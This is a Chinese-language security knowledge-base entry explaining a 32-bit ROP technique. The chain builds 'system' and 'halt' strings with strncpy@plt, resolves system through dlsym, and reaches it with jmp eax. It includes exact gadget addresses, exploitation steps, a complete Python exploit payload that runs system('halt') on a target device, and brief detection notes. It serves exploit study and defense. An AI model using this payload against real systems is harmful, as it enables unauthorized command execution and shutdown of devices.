---
id: binary-pwn-rop-i386-strncpy-build-string-dlsym-system-jmp-eax
title: 无 system 的 i386 ROP 用 dlsym 现取地址：strncpy@plt 把程序内已有字符串片段拼成 'system' 与命令到已知可写地址，dlsym(0,'system') 返回值在 eax 后 jmp eax 调 system('halt')；链首 ret 0x1bb 先跳过运行期会被改写的栈区
type: scenario
domain: binary
path: binary/pwn/rop
technique: i386-rop-strncpy-strings-dlsym-system-jmp-eax
tags:
- pwn
- rop
- i386
- dlsym
- strncpy
- system
- jmp-eax
- ret2dlsym
- no-system
- gadget
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1485
  verified_at: '2026-12-21T18:34:27+08:00'
  notes: 已对照原文全文及 18 张图核对：strncpy@plt 0x08050d00 三段拼 system、两段拼 halt，dlsym(0,'system') 后 x/i eax 得 system 地址，jmp eax 0x0804ab5b 时栈上 BBBB+halt 指针，ret 0x1bb 移栈说明均一致；原文未给受影响版本
url: /docs/binary/pwn/rop/binary-pwn-rop-i386-strncpy-build-string-dlsym-system-jmp-eax/
draft: false
kb_aliases:
- dlsym 取 system
- dlsym(0, "system") ROP
- strncpy 拼字符串 ROP
- 无 system 的 ROP
- ret2dlsym
- jmp eax 调 system
- ret 0x1bb 移栈
- strncpy@plt 构造字符串
- pop 链 dlsym
---

## 一句话结论

32 位（非 PIE）目标程序里没有 `system`、且只有一次写入 payload 的机会时：用 `strncpy@plt` 从程序里现成的只读字符串截片段、拼到已知可写地址（如 `sys`+`te`+`m` → "system"，两段拼出 "halt"），再调 `dlsym@plt(0, "system")` —— dlsym 的返回值在 `eax`，用 pop 链把参数清掉（`pop esi; pop ebp; ret`）后接 `jmp eax` 进入 `system`，栈上再放 "BBBB"（返回地址占位）+ 拼好的命令指针 → `system("halt")` 执行成功（设备关机）。链首用 `ret 0x1bb` 先跳过运行期会被程序改写的一段栈，避免 ROP 链被破坏。

## 原理

- **为什么要现取 system**：程序（32 位、非 PIE）没有导入 `system`（`p system` 报无符号），只能运行时解析。`dlsym(0, "system")` 返回 system 的地址，存在于 `eax`（原文 `x/i $eax` → `0x7772f7c7 <system>: push ebp`）。
- **为什么用 strncpy 拼字符串**：只有一次输入机会，而 `dlsym` 与 `system` 需要的参数都是字符串指针 —— 必须在调用之前把 `"system"`（函数名）和要执行的命令（本例 `"halt"`）布置到已知地址。用 `strncpy@plt` 可以把程序文件里自带的字符串片段按长度拷过去拼起来：
  - `"system"` 分 3 次写：`0x0805ab58`（"syscall" 取前 3 字节 "sys"）→ `0x0805C002`；`0x0805b38d`（取 "te" 2 字节）写到 +3；`0x0805b0ec`（"mage/jpeg" 取 "m" 1 字节）写到 +5；
  - `"halt"` 同样分 2 次（源 0x0805670f、0x0804bca1 各 2 字节）写进 `0x0805c6e0`；
  - gef 验证 `x/s 0x0805c002` → `"system"`。
- **strncpy 调用的栈布局**：`strncpy_plt`（0x08050D00）后面紧跟返回地址 = pop 链 `pppppr_addr`（0x080540b4：`pop edx; pop ebx; pop esi; pop edi; pop ebp; ret`）；cdecl 参数依次 `dest`、`src`、`n` 占 3 个 dword，strncpy 返回后 pop 链把 3 个参数加 2 个 `"B"*8` 的填充弹完，再 `ret` 进下一段（下一个 `strncpy_plt` 或 dlsym）。
- **dlsym(0, "system") 与 jmp eax**：`dlsym_plt`（0x08050C10）后面放返回地址 `pp_addr`（0x08059C04：`pop esi; pop ebp; ret`），再放两个参数 `0`（handle）、`system_addr`（"system" 指针）；dlsym 返回后 `pop esi; pop ebp; ret` 把这两个参数吃掉，`ret` 到 `jmp eax`（0x0804ab5b）；此时 `eax` = system 地址，`jmp eax` 进入 system，栈上 `"BBBB"` 作返回地址占位、`halt_addr` 作第一个参数 → `system("halt")`。
- **ret 0x1bb 移栈**：程序运行时会修改栈上的某些值，导致 ROP 链被破坏；链首放 `ret 0x1bb`（0x0805851f，原文注释在 `<Request::getDstHost(string&)+0>` 处）+ 一个 `ret`（0x0804818c）+ `"A"*0x1bb` + `ret`：`ret 0x1bb` 让 esp 一次跳过 0x1bb 字节，正好跨过会被改写的那段栈，再接到正常的 ROP 链。
- **为什么成立**：`dlsym` 走 libdl/libc 的动态符号解析（`jmp DWORD PTR ds:0x805c43c` 的 PLT），返回地址由调用者给定、返回值用 eax 传递，因此不需要泄露 libc 基址，也不需要事先知道 system 的版本偏移。

## 触发条件

- 已取得 EIP 控制并可布置 ROP 链（原文来自跨线程栈溢出覆盖线程 2 的返回地址）。
- 32 位非 PIE 程序，PLT 有 `strncpy`、`dlsym`（或能调 dlsym），且存在已知可写地址（.bss）以及 pop 链、`jmp eax` 这类 gadget。
- 程序里有可截取的只读字符串片段能拼出所需字符串（或可经任意读/写构造）。
- 只有一次 payload 写入机会也够用（字符串拼装与调用在同一链内完成）。

## 利用步骤

1. 确认程序无 system（`p system` 无符号）；确认 PLT：`strncpy@plt`=0x08050D00、`dlsym@plt`=0x08050C10；`jmp eax`=0x0804ab5b；pop 链 0x080540b4（pop edx; pop ebx; pop esi; pop edi; pop ebp; ret）、0x08059c04（pop esi; pop ebp; ret，前一条 0x08059c03 为 pop ebx; pop esi; pop ebp; ret）；`ret 0x1bb`=0x0805851f。
2. 链首 `ret 0x1bb` + `ret` + `"A"*0x1bb` + `ret`，跳过会被运行期改写的栈区。
3. 3 段 `strncpy` 在 0x0805C002 拼出 "system"（源 0x0805ab58 n=3；0x0805b38d n=2 到 +3；0x0805b0ec n=1 到 +5）。
4. 2 段 `strncpy` 在 0x0805c6e0 拼出 "halt"（源 0x0805670f、0x0804bca1 各 n=2）。
5. `dlsym(0, "system")`：`dlsym_plt` → `pp_addr`(0x08059C04) → `0` → `system_addr` → `jmp eax` 0x0804ab5b。
6. `jmp eax` 时栈上放 `"BBBB"`（system 的返回地址占位）+ `halt_addr` → `system("halt")`，原文观察到设备关机（成功执行）。

## PoC

原文 exp 的 ROP 部分（二进制与地址取自原文）：

```python
strncpy_plt = 0x08050D00
dlsym_plt   = 0x08050C10

system_addr = 0x0805C000 + 2
halt_addr   = 0x805c6e0

# 0x08059C03: pop ebx; pop esi; pop ebp; ret
pp_addr     = 0x08059C04          # pop esi; pop ebp; ret
pppppr_addr = 0x080540b4          # pop edx; pop ebx; pop esi; pop edi; pop ebp; ret
ret         = 0x0804818c
ret_1bb     = 0x0805851f          # ret 0x1bb
jmp_eax     = 0x0804ab5b

payload  = p32(ret_1bb)           # for bad string
payload += p32(ret)
payload += "A" * 0x1bb
payload += p32(ret)               # ret

payload += p32(strncpy_plt)       # "sys"
payload += p32(pppppr_addr)
payload += p32(system_addr)
payload += p32(0x0805ab58)
payload += p32(3)
payload += "B" * 8

payload += p32(strncpy_plt)       # "te"
payload += p32(pppppr_addr)
payload += p32(system_addr + 3)
payload += p32(0x0805b38d)
payload += p32(2)
payload += "B" * 8

payload += p32(strncpy_plt)       # "m"
payload += p32(pppppr_addr)
payload += p32(system_addr + 5)
payload += p32(0x0805b0ec)
payload += p32(1)
payload += "B" * 8

payload += p32(strncpy_plt)       # "ha"
payload += p32(pppppr_addr)
payload += p32(halt_addr)
payload += p32(0x0805670f)
payload += p32(2)
payload += "B" * 8

payload += p32(strncpy_plt)       # "lt"
payload += p32(pppppr_addr)
payload += p32(halt_addr + 2)
payload += p32(0x0804bca1)
payload += p32(2)
payload += "B" * 8

# call dlsym(0, "system") get system addr
payload += p32(dlsym_plt)
payload += p32(pp_addr)
payload += p32(0)
payload += p32(system_addr)

payload += p32(jmp_eax)           # jmp eax -> system
payload += "BBBB"                 # system 返回地址占位
payload += p32(halt_addr)         # system("halt")

s1.send(cyclic(1612) + payload + "B" * 0x100)
```

（原文 exp 末尾：`s1.send(cyclic(1612) + payload + "B" * 0x100)`，`s2.close()` 触发；gdb 验证 `x/s 0x0805c002` → "system"，`x/i $eax` → `<system>: push ebp`，`jmp eax` 时 `$esp` 指向 0x42424242、+4 为 0x0805c6e0 "halt"。）

## 变体与关联

- 同系列：[[binary-pwn-stack-multithread-adjacent-thread-stack-cross-thread-return-overwrite]]（本链的 EIP 来源：跨线程覆盖线程 2 返回地址）；[[binary-pwn-stack-signed-alloca-negative-esp-lift-tbuf-overwrite-return-rop]]（同源的 alloca 抬栈原语）。
- 其它「无 system」路线：ret2dlresolve → [[binary-pwn-stack-ret2dlresolve-partial-relro-32-fake-reloc]]、[[ctf-pwn-mimic-note-offbynull-unlink-bss-rop-ret2dlresolve-blind-brute]]；ret2mprotect + shellcode → [[binary-pwn-rop-i386-ret2mprotect-memcpy-stack-shellcode]]、[[binary-pwn-rop-i386-ret2mprotect-pop3-read-shellcode]]；泄露 libc 后 ret2libc → [[binary-pwn-stack-i386-two-stage-leave-ret-bss-pivot-puts-leak]]。
- 变体：`strncpy` 也可换成 `memcpy`/`stpcpy`；dlsym 的 handle 也可以用 RTLD_DEFAULT（0）；有 libc 泄露时直接 ret2libc 更简单，本手法适合无泄露/一次写入/只需拼短字符串的场合。
- 边界：程序非 PIE 才能直接写 .bss 地址与用固定 gadget；若 PLT 无 dlsym/strncpy，或栈上被运行期改写段过大（ret 0x1bb 之外还波及），需再调偏移。

## 检测与防御

- 防御：Full RELRO + 消除不必要 PLT 入口只能抬高门槛；PIE + ASLR 让地址需要泄露；
- 检测（ROP 链特征）：连续 `strncpy@plt` 调用 + pop 链 + `dlsym@plt`（handle=0）+ `jmp eax`；栈上出现 "system"/"halt" 等被拼出的字符串；进程执行 shell 命令（如 halt/reboot）或异常退出。
- 审计提示：ROP 链被运行期改写时，用 `ret N` 一次性跳过坏区；`dlsym(0,"system")` 是无 system 时通用的取地址办法。
